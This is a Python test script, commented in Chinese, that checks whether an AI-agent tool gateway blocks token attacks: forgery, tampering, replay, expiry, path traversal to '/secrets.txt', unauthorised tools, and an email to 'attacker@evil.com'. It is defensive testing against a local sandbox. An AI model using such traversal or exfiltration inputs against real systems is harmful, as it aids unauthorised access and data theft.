"""E2 令牌攻击实验：对 Ed25519 和 HMAC 两种方案各做 10 类攻击 + 1 个正常调用对照。
用法：python experiments/e2_token_attacks.py"""
import csv
import json
import os
import pathlib
import sys

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent.parent))
from audit import AuditLog
from auth_service import AuthService
from common import b64d, b64e, canon
from gateway import Gateway
from tools import USER_EMAIL, Sandbox

READ = {"path": "/docs/report.txt"}
READ_CONS = {"read_file": {"path_prefix": "/docs/"}}
MAIL_CONS = {"send_email": {"to_allow": [USER_EMAIL]}}


def read_token(auth, **kw):
    return auth.issue("s1", ["read_file"], READ_CONS, **kw)


def build_cases():
    """每个用例：(名称, 函数(auth, gw) -> 网关响应, 是否应被拦截)。"""
    def control(auth, gw):
        return gw.call(read_token(auth), "s1", "read_file", READ)

    def tamper(auth, gw):          # 改令牌内容（加工具、放宽路径），沿用旧签名
        body, sig = read_token(auth).split(".")
        claims = json.loads(b64d(body))
        claims["tools"].append("send_email")
        claims["constraints"]["read_file"]["path_prefix"] = "/"
        forged = b64e(canon(claims)) + "." + sig
        return gw.call(forged, "s1", "read_file", {"path": "/secrets.txt"})

    def forged_sig(auth, gw):      # 随机伪造签名
        body, _ = read_token(auth).split(".")
        return gw.call(body + "." + b64e(os.urandom(64)), "s1", "read_file", READ)

    def self_issued(auth, gw):     # 攻击者自建授权服务，签一个“全权限”令牌
        evil = AuthService(auth.scheme)
        token = evil.issue("s1", ["read_file", "send_email", "delete_file"])
        return gw.call(token, "s1", "read_file", {"path": "/secrets.txt"})

    def expired(auth, gw):
        return gw.call(read_token(auth, ttl=-1), "s1", "read_file", READ)

    def path_out(auth, gw):
        return gw.call(read_token(auth), "s1", "read_file", {"path": "/secrets.txt"})

    def traversal(auth, gw):
        return gw.call(read_token(auth), "s1", "read_file",
                       {"path": "/docs/../secrets.txt"})

    def tool_out(auth, gw):
        return gw.call(read_token(auth), "s1", "delete_file", {"path": "/docs/report.txt"})

    def recipient(auth, gw):
        t = auth.issue("s1", ["send_email"], MAIL_CONS)
        return gw.call(t, "s1", "send_email", {"to": "attacker@evil.com", "body": "x"})

    def replay(auth, gw):          # 一次性令牌用两次，看第二次
        t = auth.issue("s1", ["send_email"], MAIL_CONS, max_uses={"send_email": 1})
        args = {"to": USER_EMAIL, "body": "x"}
        gw.call(t, "s1", "send_email", args)
        return gw.call(t, "s1", "send_email", args)

    def cross_session(auth, gw):
        return gw.call(read_token(auth), "s2", "read_file", READ)

    return [("control (正常调用)", control, False),
            ("tamper (篡改内容)", tamper, True),
            ("forged_sig (伪造签名)", forged_sig, True),
            ("self_issued (自签令牌)", self_issued, True),
            ("expired (过期)", expired, True),
            ("path_out (越权路径)", path_out, True),
            ("traversal (路径穿越)", traversal, True),
            ("tool_out (越权工具)", tool_out, True),
            ("recipient (越权收件人)", recipient, True),
            ("replay (超次重放)", replay, True),
            ("cross_session (跨会话)", cross_session, True)]


def main():
    rows = []
    for scheme in ("ed25519", "hmac"):
        for name, fn, should_block in build_cases():
            auth = AuthService(scheme)                      # 每个用例用全新环境
            gw = Gateway(auth.verifier(), Sandbox().registry(), AuditLog())
            resp = fn(auth, gw)
            rows.append({"scheme": scheme, "case": name, "should_block": should_block,
                         "blocked": not resp["ok"], "reason": resp.get("error", "")})
    out = pathlib.Path(__file__).resolve().parent.parent / "results"
    with open(out / "e2_token_attacks.csv", "w", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, fieldnames=rows[0].keys())
        w.writeheader()
        w.writerows(rows)
    for scheme in ("ed25519", "hmac"):
        atk = [r for r in rows if r["scheme"] == scheme and r["should_block"]]
        ctl = [r for r in rows if r["scheme"] == scheme and not r["should_block"]]
        print(f"{scheme}: 拦截率 {sum(r['blocked'] for r in atk)}/{len(atk)}，"
              f"正常调用通过 {sum(not r['blocked'] for r in ctl)}/{len(ctl)}")
    for r in rows:
        print(f"  {r['scheme']:8} {r['case']:24} blocked={r['blocked']!s:5} {r['reason']}")


if __name__ == "__main__":
    main()
